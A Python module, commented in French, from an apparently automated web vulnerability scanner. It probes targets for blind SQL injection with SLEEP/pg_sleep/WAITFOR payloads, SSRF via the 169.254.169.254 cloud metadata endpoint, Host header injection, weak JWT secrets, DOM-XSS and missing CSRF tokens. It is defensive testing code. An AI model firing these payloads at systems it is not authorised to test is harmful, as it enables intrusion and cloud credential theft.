"""Détection approfondie — au-delà des probes réfléchies basiques.

- SQLi aveugle (time-based + boolean-based)
- DOM-XSS (analyse statique source → sink dans le JS)
- Analyse JWT (alg:none, secret faible, exp, claims sensibles)
- SSRF (haute précision via signatures de métadonnées cloud)
- CSRF (formulaires POST sans jeton anti-CSRF)
- Injection d'en-tête Host / X-Forwarded-Host

Chaque finding embarque sa preuve (requête + extrait de réponse).
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
from typing import Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlencode, urljoin, urlparse

from .base import Finding, ScanContext
from .wordlists import INJECTABLE_PARAMS

SLEEP = 4  # secondes

TIME_PAYLOADS = [
    ("mysql", "' AND SLEEP({t})-- -"),
    ("mysql-num", "1 AND SLEEP({t})"),
    ("postgres", "' AND (SELECT 1 FROM pg_sleep({t}))-- -"),
    ("mssql", "'; WAITFOR DELAY '0:0:{t}'-- -"),
]

SSRF_PARAMS = {"url", "uri", "link", "src", "dest", "callback", "webhook",
               "image", "img", "feed", "host", "domain", "site", "load",
               "fetch", "proxy", "u", "target", "to", "out", "view", "page"}

SSRF_MARKERS = ("ami-id", "instance-id", "meta-data", "iam/security-credentials",
                "computeMetadata", "169.254.169.254")

# DOM-XSS — sources contrôlables et sinks dangereux
DOM_SOURCES = r"(location\s*\.\s*(?:hash|search|href|pathname)|location(?![\w.])|document\s*\.\s*(?:URL|documentURI|referrer|cookie|baseURI)|window\s*\.\s*name|\.referrer|localStorage|sessionStorage|(?:msg|event|e)\s*\.\s*data)"
DOM_SINKS = r"(\.innerHTML|\.outerHTML|document\s*\.\s*write(?:ln)?|\.insertAdjacentHTML|\beval\s*\(|new\s+Function\s*\(|\.html\s*\(|\$\s*\(\s*[^)]*\bhtml|setTimeout\s*\(\s*[\"'`]|setInterval\s*\(\s*[\"'`])"
_DOM_SINK_RE = re.compile(DOM_SINKS, re.I)
_DOM_SOURCE_RE = re.compile(DOM_SOURCES, re.I)

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{0,}")
JWT_WEAK_SECRETS = [
    "secret", "password", "123456", "key", "jwt", "admin", "changeme",
    "your-256-bit-secret", "secretkey", "private", "token", "supersecret",
    "qwerty", "test", "default",
]

FORM_METHOD_RE = re.compile(r"""method\s*=\s*["']?\s*post""", re.I)
CSRF_FIELD_RE = re.compile(r"""name\s*=\s*["']?[^"'>]*(csrf|token|_token|authenticity|nonce|verif)""", re.I)


async def run_deep(engine, ctx: ScanContext, session, add: Callable) -> None:
    """Point d'entrée — appelé par DetectionEngine.run() en phase approfondie."""
    await engine._emit(ctx.session_id, "phase_changed", {
        "phase": "deep", "label": "Analyse approfondie (SQLi aveugle, DOM-XSS, JWT, SSRF, CSRF)",
    })

    # statique d'abord (0 requête)
    await _dom_xss(ctx, add)
    await _jwt_analysis(ctx, add)
    await _csrf(ctx, add)

    # actif ensuite (gardé strict pour la perf)
    if ctx.running():
        await _host_header_injection(engine, ctx, session, add)

    targets = [u for u in ctx.urls if urlparse(u).query][:2]
    for url in targets:
        if not ctx.running():
            break
        await _blind_sqli(engine, ctx, session, url, add)
        await _ssrf(engine, ctx, session, url, add)


# ── SQLi aveugle (time-based + boolean) ─────────────────────────

async def _blind_sqli(engine, ctx, session, url: str, add: Callable) -> None:
    parsed = urlparse(url)
    params = list(parse_qs(parsed.query).keys())[:2]
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    for param in params:
        if not ctx.running():
            break

        # référence de timing
        _, base_body, base_ms = await engine._fetch(session, url)

        # ── time-based (logique en delta : robuste aux serveurs lents) ──
        # le délai injecté doit ajouter ≥70% de SLEEP au temps de base, et un
        # payload témoin SLEEP(0) doit rester proche du temps de base.
        flagged = False
        delay_ms = SLEEP * 1000
        for db, tmpl in TIME_PAYLOADS[:2]:
            payload = tmpl.format(t=SLEEP)
            probe = f"{base}?{urlencode({param: payload})}"
            _, _, slow_ms = await engine._fetch(session, probe)
            await engine._emit(ctx.session_id, "http_request", {
                "method": "GET", "url": probe, "status": 0,
                "duration_ms": int(slow_ms), "payload": payload, "param": param,
            })
            if slow_ms - base_ms >= delay_ms * 0.7:
                # confirmation : SLEEP(0) doit retomber près de la référence
                fast_payload = tmpl.format(t=0)
                fast_probe = f"{base}?{urlencode({param: fast_payload})}"
                _, _, fast_ms = await engine._fetch(session, fast_probe)
                # validé seulement si le témoin est nettement plus rapide que le délai injecté
                validated = (slow_ms - fast_ms) >= delay_ms * 0.6
                if not validated and fast_ms >= delay_ms * 0.7:
                    # le "témoin" est lui aussi lent → probablement du jitter, on ignore
                    continue
                add(Finding(
                    type="Blind SQL Injection",
                    severity="critical",
                    url=probe, param=param, payload=payload,
                    method="GET",
                    request=f"GET {probe}",
                    response=f"Réponse retardée de {slow_ms:.0f}ms (réf {base_ms:.0f}ms, témoin {fast_ms:.0f}ms)",
                    poc=f"curl -i -sk --max-time 30 '{probe}'",
                    evidence=f"SQLi aveugle time-based ({db}) — délai injecté de {SLEEP}s observé",
                    cve="CWE-89", category="injection", owasp="A03:2021",
                    detector="blind-sqli-time", signature=f"time_{db}",
                    confidence=0.9 if validated else 0.7, validated=validated,
                    tags=["sqli", "blind", "time-based"],
                ))
                flagged = True
                break

        if flagged or not ctx.running():
            continue

        # ── boolean-based ──
        true_payload = "1' AND '1'='1"
        false_payload = "1' AND '1'='2"
        true_url = f"{base}?{urlencode({param: true_payload})}"
        false_url = f"{base}?{urlencode({param: false_payload})}"
        _, true_body, _ = await engine._fetch(session, true_url)
        _, false_body, _ = await engine._fetch(session, false_url)
        lt, lf, lb = len(true_body), len(false_body), len(base_body)
        # garde-fous : réponse non triviale, "vrai" ≈ référence, "faux" nettement différent (≥15%)
        if lb > 200 and lt and abs(lt - lb) <= max(40, lb * 0.03) and abs(lt - lf) > max(120, lb * 0.15):
            add(Finding(
                type="Blind SQL Injection",
                severity="high",
                url=true_url, param=param, payload="1' AND '1'='1 / '2",
                method="GET",
                request=f"GET {true_url}  (vs  AND '1'='2)",
                response=f"Taille réponse: vrai={lt}o ≈ réf={lb}o, faux={lf}o (Δ significatif)",
                poc=f"curl -s '{true_url}' | wc -c ; curl -s '{false_url}' | wc -c",
                evidence="SQLi aveugle boolean-based — réponse vrai/faux différentielle",
                cve="CWE-89", category="injection", owasp="A03:2021",
                detector="blind-sqli-bool", signature="boolean",
                confidence=0.75, validated=True,
                tags=["sqli", "blind", "boolean"],
            ))


# ── DOM-XSS (analyse statique) ──────────────────────────────────

async def _dom_xss(ctx: ScanContext, add: Callable) -> None:
    for url, body in ctx.bodies.items():
        if not body or (".js" not in url and "javascript" not in url and "<script" not in body.lower()):
            continue
        sample = body[:300_000]
        flagged = 0
        for sink_m in _DOM_SINK_RE.finditer(sample):
            start = max(0, sink_m.start() - 250)
            window = sample[start:sink_m.start() + 40]
            src_m = _DOM_SOURCE_RE.search(window)
            if src_m:
                snippet = sample[max(0, sink_m.start() - 60):sink_m.start() + 50].replace("\n", " ").strip()
                add(Finding(
                    type="DOM-based XSS",
                    severity="medium",
                    url=url,
                    method="GET",
                    request=f"(analyse statique du JS) {url}",
                    response=f"…{snippet[:140]}…",
                    poc=f"# Inspecter le flux dans {urlparse(url).path} — source: {src_m.group(0)} → sink: {sink_m.group(0)}",
                    evidence=f"Flux DOM-XSS potentiel — source `{src_m.group(0)}` vers sink `{sink_m.group(0).strip()}`",
                    cve="CWE-79", category="injection", owasp="A03:2021",
                    detector="dom-xss-static", signature="dom_sink",
                    confidence=0.5,
                    tags=["xss", "dom", "client-side"],
                ))
                flagged += 1
                if flagged >= 2:
                    break


# ── Analyse JWT ─────────────────────────────────────────────────

def _b64url_decode(seg: str) -> bytes:
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg.encode())


async def _jwt_analysis(ctx: ScanContext, add: Callable) -> None:
    seen: set = set()
    sources = list(ctx.bodies.items())
    for url, body in sources:
        if not body:
            continue
        for token in JWT_RE.findall(body[:200_000]):
            parts = token.split(".")
            if len(parts) < 2:
                continue
            try:
                header = json.loads(_b64url_decode(parts[0]))
                payload = json.loads(_b64url_decode(parts[1]))
            except Exception:
                continue
            tid = token[:40]
            if tid in seen:
                continue
            seen.add(tid)

            alg = str(header.get("alg", "")).lower()
            issues: List[str] = []
            severity = "low"
            sig = "jwt"

            if alg == "none":
                issues.append("alg:none — signature non vérifiée (contrefaçon de jeton possible)")
                severity, sig = "critical", "alg_none"
            elif alg.startswith("hs") and len(parts) == 3:
                cracked = _crack_hs(parts[0], parts[1], parts[2], alg)
                if cracked:
                    issues.append(f"secret HMAC faible deviné: « {cracked} » — forge de jeton possible")
                    severity, sig = "critical", "weak_secret"

            if "exp" not in payload:
                issues.append("pas de claim `exp` — jeton sans expiration")
                severity = "high" if severity == "low" else severity
            for claim in ("role", "admin", "is_admin", "isAdmin", "scope", "permissions"):
                if claim in payload:
                    issues.append(f"claim d'autorisation `{claim}` présent — cible de falsification")
                    break

            if not issues:
                continue

            redacted = {k: ("…" if k in ("password", "secret") else v) for k, v in list(payload.items())[:8]}
            add(Finding(
                type="JWT faible",
                severity=severity,
                url=url,
                method="GET",
                request=f"Jeton exposé dans la réponse de {url}",
                response=f"header={json.dumps(header)[:120]} · payload={json.dumps(redacted, ensure_ascii=False)[:160]}",
                poc=f"# Décoder/forger : jwt.io — header alg={header.get('alg')}",
                evidence="JWT — " + " ; ".join(issues),
                cve="CWE-347", category="auth", owasp="A02:2021",
                detector="jwt-analysis", signature=sig,
                confidence=0.85 if sig in ("alg_none", "weak_secret") else 0.6,
                validated=sig in ("alg_none", "weak_secret"),
                tags=["jwt", "auth", "crypto"],
            ))


def _crack_hs(h: str, p: str, sig: str, alg: str) -> Optional[str]:
    digestmod = {"hs256": hashlib.sha256, "hs384": hashlib.sha384, "hs512": hashlib.sha512}.get(alg)
    if not digestmod:
        return None
    signing_input = f"{h}.{p}".encode()
    try:
        want = _b64url_decode(sig)
    except Exception:
        return None
    for secret in JWT_WEAK_SECRETS:
        mac = hmac.new(secret.encode(), signing_input, digestmod).digest()
        if hmac.compare_digest(mac, want):
            return secret
    return None


# ── SSRF (haute précision) ──────────────────────────────────────

async def _ssrf(engine, ctx, session, url: str, add: Callable) -> None:
    parsed = urlparse(url)
    params = [p for p in parse_qs(parsed.query) if p.lower() in SSRF_PARAMS][:2]
    if not params:
        return
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    marker = "http://169.254.169.254/latest/meta-data/"

    for param in params:
        if not ctx.running():
            break
        probe = f"{base}?{urlencode({param: marker})}"
        resp, body, elapsed = await engine._fetch(session, probe, allow_redirects=False)
        await engine._emit(ctx.session_id, "http_request", {
            "method": "GET", "url": probe, "status": resp.status if resp else 0,
            "duration_ms": int(elapsed), "payload": marker, "param": param,
        })
        if resp and resp.status in (200, 201) and any(m in body for m in SSRF_MARKERS):
            add(Finding(
                type="SSRF",
                severity="high",
                url=probe, param=param, payload=marker,
                method="GET",
                request=f"GET {probe}",
                response=f"Réponse contenant des métadonnées cloud: …{body[:120]}…",
                poc=f"curl -i -sk '{probe}'",
                evidence="SSRF confirmé — le serveur a récupéré l'endpoint de métadonnées cloud (169.254.169.254)",
                cve="CWE-918", category="ssrf", owasp="A10:2021",
                detector="ssrf-metadata", signature="cloud_metadata",
                confidence=0.85, validated=True,
                tags=["ssrf", "cloud"],
            ))


# ── CSRF (formulaires POST sans jeton) ──────────────────────────

async def _csrf(ctx: ScanContext, add: Callable) -> None:
    flagged: set = set()
    for url, body in ctx.bodies.items():
        if not body or "<form" not in body.lower():
            continue
        for m in re.finditer(r"<form\b([^>]*)>(.*?)</form>", body[:300_000], re.I | re.S):
            attrs, inner = m.group(1), m.group(2)
            if not FORM_METHOD_RE.search(attrs):
                continue
            if CSRF_FIELD_RE.search(inner):
                continue
            if url in flagged:
                continue
            flagged.add(url)
            add(Finding(
                type="CSRF — jeton absent",
                severity="medium",
                url=url,
                method="POST",
                request=f"<form method=post> sur {url}",
                response="Aucun champ caché de type csrf/token/nonce détecté dans le formulaire",
                poc="# Rejouer la soumission POST depuis une origine tierce sans le cookie SameSite",
                evidence="Formulaire POST sans jeton anti-CSRF — vérifier SameSite et l'origine",
                cve="CWE-352", category="csrf", owasp="A01:2021",
                detector="csrf-form", signature="missing_token",
                confidence=0.55,
                tags=["csrf", "forms"],
            ))
            break


# ── Injection d'en-tête Host ────────────────────────────────────

async def _host_header_injection(engine, ctx, session, add: Callable) -> None:
    evil = "evil.phantom.test"
    for hdr in ("Host", "X-Forwarded-Host"):
        if not ctx.running():
            break
        resp, body, elapsed = await engine._fetch(
            session, ctx.canonical_url, headers={hdr: evil}, allow_redirects=False,
        )
        if not resp:
            continue
        location = resp.headers.get("Location", "")
        reflected_loc = evil in location
        reflected_body = evil in body[:50_000]
        if not (reflected_loc or reflected_body):
            continue
        # reflet dans Location/redirect = exploitable (cache poisoning / reset) ;
        # reflet uniquement dans le corps = piste plus faible (souvent page d'erreur).
        if reflected_loc:
            sev, conf, where = "medium", 0.75, "l'en-tête Location (redirect)"
        else:
            sev, conf, where = "low", 0.45, "le corps de réponse (à confirmer)"
        add(Finding(
            type="Host Header Injection",
            severity=sev,
            url=ctx.canonical_url, payload=f"{hdr}: {evil}",
            method="GET",
            request=f"GET {ctx.canonical_url}  avec  {hdr}: {evil}",
            response=f"Valeur reflétée dans {where}: {(location or evil)[:120]}",
            poc=f"curl -i -sk -H '{hdr}: {evil}' '{ctx.canonical_url}'",
            evidence=f"En-tête {hdr} reflété sans validation dans {where} — empoisonnement de cache / reset password",
            cve="CWE-644", category="misconfiguration", owasp="A05:2021",
            detector="host-header", signature=hdr.lower(),
            confidence=conf,
            tags=["host-header", "cache-poisoning"],
        ))
